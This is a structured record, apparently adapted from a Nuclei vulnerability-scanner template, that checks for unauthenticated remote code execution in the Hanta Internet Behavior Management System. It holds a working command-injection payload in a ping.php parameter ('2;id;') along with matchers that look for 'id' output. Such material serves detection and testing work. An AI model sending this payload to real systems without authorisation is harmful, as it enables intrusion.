# Slot: 0b4da5b7ffdee691
## Domain
security/nuclei/high

## Invariant
Hanta Internet Behavior Management System - Remote Code Execution

## Context
tags: hanta, rce, unauth, vuln
cwe: CWE-78
provenance: nuclei-templates/http/vulnerabilities/other/hanta-rce.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/dgn/dgn_tools/ping.php?ipdm=2;id;']

## Gate
- regex part=body values=['uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4O/uAR0NERL7BxoCDgET/+kiC/gVAQ/yBiP05v3K+/cGAQ8H8ff4BQED/Q367gcFAAcPBPELBuQjGvoR/BPXFwQH+vb8AvwQ/xMWE/kH8RDz8f7tCwDzGRgH8QwX+ugAAwPyf/MG+PQmBPHj/w0LDw3iDukUDAD4AwsX6woBCBv8BfkJBPz5ARXpFe3++f/w+Az0Bff8Ayf9/vIIFAkE8v/m9TP70gMQD/3rBgH06/oGDvIk+u/8E/YE9A8N9d/z9wEAD//y/fEyGwP05v346wDy/Qz4/eHyDB0jBO4R9Ij7A+/16fruBwwiE+XY+god/u8Q+e7v9AIRKwwJ7v0GDeEIA/YcEevt+A7iCu336iL58wr6Ef368P35CQ0O8+oX+/kGGvHuNhH3//Xr7QIPAQAQ+PkN+vYj+v8F/PAOCpXtCf7t9BHn3w0CGfjzCAwU8QT3APc7CRAA7BEJ+e4GE/sD+gXzAf7qDPvzDvcD9Ab0C/fvDhQUD/Dh/gwLGAnz

## Metadata
- source: marked
- severity: high
